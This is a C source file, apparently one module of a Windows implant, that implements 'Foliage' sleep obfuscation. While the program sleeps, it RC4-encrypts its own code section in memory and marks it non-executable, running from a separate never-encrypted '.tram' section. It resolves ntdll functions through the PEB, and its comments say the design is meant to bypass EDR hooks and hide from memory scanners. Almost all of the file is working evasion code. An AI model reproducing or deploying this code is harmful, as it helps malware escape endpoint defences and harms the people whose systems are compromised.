/**
 * Foliage Sleep — Sleep Obfuscation via Dedicated .tram Section (Module 4)
 *
 * ARCHITECTURE: Separate Linker Section (Production-Correct)
 * ============================================================
 * Problem with naive heap-copy approach:
 *   GCC/MinGW compiles C functions with RIP-relative relocations baked in.
 *   Copying function bytes to a different address and calling them causes
 *   those relocations to resolve to wrong addresses → instant crash.
 *
 * Solution: Place the sleep-critical code in a DEDICATED LINKER SECTION
 *   (.tram) that is EXCLUDED from the encryption range. The .text section
 *   encrypts only MAIN CODE. The .tram section (trampoline + guard code)
 *   stays RX throughout — it is the execution engine during sleep.
 *
 * Memory map during sleep:
 *   .text  → PAGE_READWRITE  + RC4 encrypted   (invisible to memory scanner)
 *   .tram  → PAGE_EXECUTE_READ (never changed) (engine running here)
 *
 * Compiler directives used:
 *   __attribute__((section(".tram"))) — places function in .tram not .text
 *   __attribute__((noinline))         — prevents inlining into .text
 *   __attribute__((used))             — prevents DCE removal
 *
 * Why RC4 (inline implementation):
 *   - No external DLL dependency (advapi32/cryptsp eliminated)
 *   - EDRs can't hook an inline function — nothing to intercept
 *   - Byte-aligned stream cipher, no padding
 *   - Idempotent: encrypt(encrypt(X)) = X with same key
 *
 * Why NtProtectVirtualMemory via direct syscall:
 *   - EDRs hook VirtualProtect in kernel32/ntdll userland
 *   - Direct syscall bypasses ALL userland hooks
 */

#ifdef _WIN32

#include <windows.h>
#include <winternl.h>
#include "peb_resolver.h"

/* =========================================================================
 * Internal types
 * ========================================================================= */

typedef NTSTATUS (NTAPI *fn_NtProtectVirtualMemory)(
    HANDLE   ProcessHandle,
    PVOID   *BaseAddress,
    PSIZE_T  RegionSize,
    ULONG    NewProtect,
    PULONG   OldProtect
);

typedef NTSTATUS (NTAPI *fn_NtWaitForSingleObject)(
    HANDLE         Handle,
    BOOLEAN        Alertable,
    PLARGE_INTEGER Timeout
);

typedef NTSTATUS (NTAPI *fn_NtClose)(HANDLE Handle);

typedef NTSTATUS (NTAPI *fn_NtCreateEvent)(
    PHANDLE      EventHandle,
    ACCESS_MASK  DesiredAccess,
    PVOID        ObjectAttributes,
    DWORD        EventType,
    BOOLEAN      InitialState
);

/* =========================================================================
 * Trampoline parameter block
 * =========================================================================
 * All data the .tram functions need — passed via pointer so no globals.
 * Lives on the CALLER's stack (never in .text during encryption).
 */
typedef struct {
    unsigned char             *text_start;  /* start of region to encrypt */
    DWORD                      text_size;   /* size in bytes               */
    fn_NtProtectVirtualMemory  NtProtect;
    fn_NtWaitForSingleObject   NtWait;
    HANDLE                     h_event;
    unsigned int               sleep_ms;
    unsigned char              key_buf[16]; /* per-sleep RC4 key           */
} TRAMPOLINE_PARAMS;

/* =========================================================================
 * .tram section — executes DURING .text encryption
 * =========================================================================
 * Functions here are in a separate PE section, never encrypted.
 * The __attribute__((section(".tram"))) ensures the linker places them
 * outside .text. They may reference function pointers ONLY via params —
 * no .text globals, no .bss, no imports.
 *
 * Stack layout safety: params is on the caller's thread stack.
 * Thread stacks are never in .text, so they remain readable + writable
 * even when .text is encrypted.
 */

/**
 * Inline RC4 — runs from .tram during .text encryption.
 *
 * WHY NOT SystemFunction032:
 *   SystemFunction032 lives in advapi32.dll (forwarded to cryptsp.dll).
 *   EDRs monitor LoadLibraryA("advapi32.dll") calls, hook SystemFunction032,
 *   and flag processes that call it during memory protection changes.
 *   Inline RC4 has ZERO external dependencies — nothing to hook or detect.
 *
 * RC4 is a byte-at-a-time stream cipher. With the same key, encrypt(decrypt(x)) = x.
 * This idempotent property means the same function encrypts AND decrypts.
 */
static void __attribute__((section(".tram"), noinline, used))
tram_rc4_crypt(unsigned char *data, DWORD data_len,
               const unsigned char *key, DWORD key_len)
{
    unsigned char S[256];
    unsigned int i, j;

    /* KSA (Key-Scheduling Algorithm) */
    for (i = 0; i < 256; i++) S[i] = (unsigned char)i;
    for (i = 0, j = 0; i < 256; i++) {
        j = (j + S[i] + key[i % key_len]) & 0xFF;
        unsigned char tmp = S[i]; S[i] = S[j]; S[j] = tmp;
    }

    /* PRGA (Pseudo-Random Generation Algorithm) + XOR */
    i = 0; j = 0;
    for (DWORD n = 0; n < data_len; n++) {
        i = (i + 1) & 0xFF;
        j = (j + S[i]) & 0xFF;
        unsigned char tmp = S[i]; S[i] = S[j]; S[j] = tmp;
        data[n] ^= S[(S[i] + S[j]) & 0xFF];
    }

    /* Scrub S-box from stack — prevents key schedule leaking */
    SecureZeroMemory(S, sizeof(S));
}

static void __attribute__((section(".tram"), noinline, used))
tram_sleep_impl(TRAMPOLINE_PARAMS *p)
{
    PVOID   addr = p->text_start;
    SIZE_T  size = (SIZE_T)p->text_size;
    ULONG   old  = 0;

    /* — ENCRYPT PHASE — */
    /* .text → RW via direct syscall (bypasses hooks) */
    p->NtProtect((HANDLE)-1, &addr, &size, PAGE_READWRITE, &old);

    /* RC4 encrypt in-place — inline, zero imports */
    tram_rc4_crypt(p->text_start, p->text_size, p->key_buf, 16);

    /* — SLEEP PHASE — */
    /* We are executing from .tram, not .text. DEP is safe. */
    {
        LARGE_INTEGER to;
        to.QuadPart = -((LONGLONG)p->sleep_ms * 10000LL);
        p->NtWait(p->h_event, FALSE, &to);
    }

    /* — DECRYPT PHASE — */
    /* RC4 with same key = decrypt (stream cipher idempotent) */
    tram_rc4_crypt(p->text_start, p->text_size, p->key_buf, 16);

    /* .text → RX (caller returns here after we exit) */
    addr = p->text_start;
    size = (SIZE_T)p->text_size;
    p->NtProtect((HANDLE)-1, &addr, &size, PAGE_EXECUTE_READ, &old);
}

/* Sentinel placed just after tram_sleep_impl so we can measure its size */
static void __attribute__((section(".tram"), noinline, used))
tram_end_sentinel(void) { /* address marker only */ }

/* =========================================================================
 * Module state (in .bss — zero-initialized, not encrypted)
 * ========================================================================= */

static struct {
    unsigned char            *text_start;
    DWORD                     text_size;
    fn_NtProtectVirtualMemory NtProtect;
    fn_NtWaitForSingleObject  NtWait;
    fn_NtClose                NtClose;
    fn_NtCreateEvent          NtCreateEvent;
    HANDLE                    h_event;
    int                       ready;
} g_foliage;

typedef void (*trampoline_fn)(TRAMPOLINE_PARAMS *);

/* =========================================================================
 * Internal helpers (.text — encrypted during sleep, that's fine)
 * ========================================================================= */

static int locate_text_section(void) {
#ifdef _WIN64
    PEB *peb = (PEB *)__readgsqword(0x60);
#else
    PEB *peb = (PEB *)__readfsdword(0x30);
#endif
    if (!peb || !peb->Ldr) return 0;

    /* In MinGW's winternl.h, PEB.Reserved3 is PVOID[2] starting at offset 0x08.
     * Reserved3[0] = Mutant (0x08), Reserved3[1] = ImageBaseAddress (0x10).
     * Verified below at compile time against the Windows x64 ABI. */
#ifdef _WIN64
    _Static_assert(
        __builtin_offsetof(PEB, Reserved3) + sizeof(PVOID) == 0x10,
        "PEB.Reserved3[1] must be ImageBaseAddress at offset 0x10");
#endif
    unsigned char *base = (unsigned char *)peb->Reserved3[1];
    if (!base) return 0;

    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return 0;

    IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return 0;

    IMAGE_SECTION_HEADER *sec = IMAGE_FIRST_SECTION(nt);

    /*
     * CHARACTERISTICS-BASED SECTION SEARCH  (replaces name-based ".text" check)
     *
     * WHY THE OLD CHECK BROKE:
     *   The PE spec allows the Name field (8 bytes) to contain a '/' followed
     *   by a decimal string-table offset when the section name is > 8 chars
     *   (e.g. ".text.startup" → "/42").  When COM APIs (IShellLinkW) and
     *   obfstr! were added, MinGW's linker reorganised the PE and began using
     *   these string-table offsets.  sec->Name[0] == '/' != '.' → no match.
     *
     * FIX: Check Characteristics flags, which the PE loader MUST set correctly
     *   regardless of the name or linker version:
     *     IMAGE_SCN_CNT_CODE    (0x00000020) — section contains executable code
     *     IMAGE_SCN_MEM_EXECUTE (0x20000000) — section is executable in memory
     *
     * LARGEST-SECTION POLICY:
     *   After adding COM linkage the linker may produce several small CODE+EXEC
     *   sections (e.g. .tram, import stubs).  We want the main code body.
     *   Solution: walk all sections, track the one with the greatest usable
     *   size, pick it at the end.  This is O(N) with one extra pass — trivial.
     */
    #define CODE_EXEC_FLAGS  (0x00000020u | 0x20000000u)   /* CNT_CODE | MEM_EXECUTE */

    IMAGE_SECTION_HEADER *best     = NULL;
    DWORD                 best_sz  = 0;

    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {

        /* Skip sections that are not executable code */
        if ((sec->Characteristics & CODE_EXEC_FLAGS) != CODE_EXEC_FLAGS)
            continue;

        /* Skip the .tram trampoline section (it is intentionally tiny and
         * must stay RX at all times — encrypting it would crash us). */
        if (sec->Name[0] == '.' && sec->Name[1] == 't' &&
            sec->Name[2] == 'r' && sec->Name[3] == 'a' &&
            sec->Name[4] == 'm')
            continue;

        /* Compute usable byte count: prefer VirtualSize (live), fall back
         * to SizeOfRawData (file-padded).  A zero VirtualSize means the
         * linker didn't fill it in — use SizeOfRawData in that case. */
        DWORD vsz = sec->Misc.VirtualSize;
        DWORD rsz = sec->SizeOfRawData;
        DWORD sz  = (vsz > 0 && vsz < rsz) ? vsz : rsz;

        if (sz > best_sz) {
            best    = sec;
            best_sz = sz;
        }
    }

    if (!best || best_sz == 0) return 0;

    g_foliage.text_start = base + best->VirtualAddress;
    g_foliage.text_size  = best_sz;
    return 1;

    #undef CODE_EXEC_FLAGS
}

static void generate_key(unsigned char key[16]) {
    /* Two RDTSC reads, mixed with splitmix64 finalizer for entropy */
    for (int i = 0; i < 16; i += 8) {
        unsigned long long v = __rdtsc();
        v ^= (v >> 17);
        v *= 0xBF58476D1CE4E5B9ULL;
        v ^= (v >> 31);
        v *= 0x94D049BB133111EBULL;
        v ^= (v >> 32);
        *(unsigned long long *)(key + i) = v;
    }
}

/* =========================================================================
 * Public API
 * ========================================================================= */

int foliage_init(void) {
    if (g_foliage.ready) return 1;

    /* 1. Locate .text */
    if (!locate_text_section()) return 0;

    /* 2. Resolve all APIs via PEB (zero imports) */
    g_foliage.NtProtect = (fn_NtProtectVirtualMemory)
        peb_resolve_ntdll(H_NtProtectVirtualMemory);
    g_foliage.NtWait = (fn_NtWaitForSingleObject)
        peb_resolve_ntdll(H_NtWaitForSingleObject);
    g_foliage.NtClose = (fn_NtClose)
        peb_resolve_ntdll(H_NtClose);
    g_foliage.NtCreateEvent = (fn_NtCreateEvent)
        peb_resolve_ntdll(H_NtCreateEvent);
    /* No advapi32/SystemFunction032 dependency — RC4 is inline in .tram.
     * This eliminates the LoadLibraryA("advapi32.dll") call that EDRs flag
     * and the SystemFunction032→cryptsp.dll forwarder chain they hook. */

    if (!g_foliage.NtProtect || !g_foliage.NtWait  ||
        !g_foliage.NtClose   || !g_foliage.NtCreateEvent) {
        return 0;
    }

    /* 3. Create waitable event (avoids CreateEventW kernel32 import) */
    NTSTATUS st = g_foliage.NtCreateEvent(
        &g_foliage.h_event,
        EVENT_ALL_ACCESS,
        NULL,
        1,     /* SynchronizationEvent */
        FALSE  /* not signaled */
    );
    if (st != 0 || !g_foliage.h_event) return 0;

    /* 4. Verify .tram section is callable.
     * A direct NULL check on a static function address is always-true (the
     * compiler knows it can't be NULL). Use a volatile read through the typed
     * pointer so the optimizer cannot constant-fold the check away, making it
     * an actual runtime guard that works even if the linker discards .tram. */
    trampoline_fn volatile tram_check = (trampoline_fn)tram_sleep_impl;
    if (!tram_check) return 0;

    g_foliage.ready = 1;
    return 1;
}

void foliage_obfuscated_sleep(unsigned int ms) {
    if (!g_foliage.ready) return;

    /*
     * Build param block on THREAD STACK.
     *
     * CRITICAL: The return address pushed by this function's CALL instruction
     * is in .text. After tram_sleep_impl runs and restores .text to RX,
     * control returns here (RIP back in .text, which is now executable).
     * This is correct — .text is RX before we enter tram and after we exit.
     * It is ONLY RW (encrypted) while we are INSIDE tram_sleep_impl.
     *
     * Stack layout:
     *   [foliage_obfuscated_sleep frame — in .text, caller's RSP]
     *     → CALL tram_sleep_impl  ← return addr pushed here (in .text)
     *         [tram frame — executing from .tram section]
     *           → NtProtect(.text → RW)   ← CALL return addr in .tram (safe)
     *           → rc4_crypt(encrypt .text) ← CALL return addr in .tram (safe)
     *           → NtWait(sleep)            ← CALL return addr in .tram (safe)
     *           → rc4_crypt(decrypt .text) ← CALL return addr in .tram (safe)
     *           → NtProtect(.text → RX)   ← CALL return addr in .tram (safe)
     *         ← RET (pops .text return addr, .text now RX → OK)
     *   [back here in .text]
     *
     * The ONE return address in .text that is on the stack while .text is
     * encrypted: the return from THIS function. That's fine — we only FETCH
     * from that address after decryption restores RX.
     */
    TRAMPOLINE_PARAMS p;
    p.text_start = g_foliage.text_start;
    p.text_size  = g_foliage.text_size;
    p.NtProtect  = g_foliage.NtProtect;
    p.NtWait     = g_foliage.NtWait;
    p.h_event    = g_foliage.h_event;
    p.sleep_ms   = ms;
    generate_key(p.key_buf);

    /* Call trampoline — executes from .tram section (never encrypted) */
    ((trampoline_fn)tram_sleep_impl)(&p);

    /* Scrub key material from stack before returning */
    SecureZeroMemory(&p, sizeof(p));
}

void foliage_cleanup(void) {
    if (g_foliage.NtClose && g_foliage.h_event) {
        g_foliage.NtClose(g_foliage.h_event);
        g_foliage.h_event = NULL;
    }
    g_foliage.ready = 0;
}

int foliage_is_active(void) {
    return g_foliage.ready;
}

#else
/* Non-Windows stubs */
int  foliage_init(void)                        { return 0; }
void foliage_obfuscated_sleep(unsigned int ms) { (void)ms; }
void foliage_cleanup(void)                     {}
int  foliage_is_active(void)                   { return 0; }
#endif
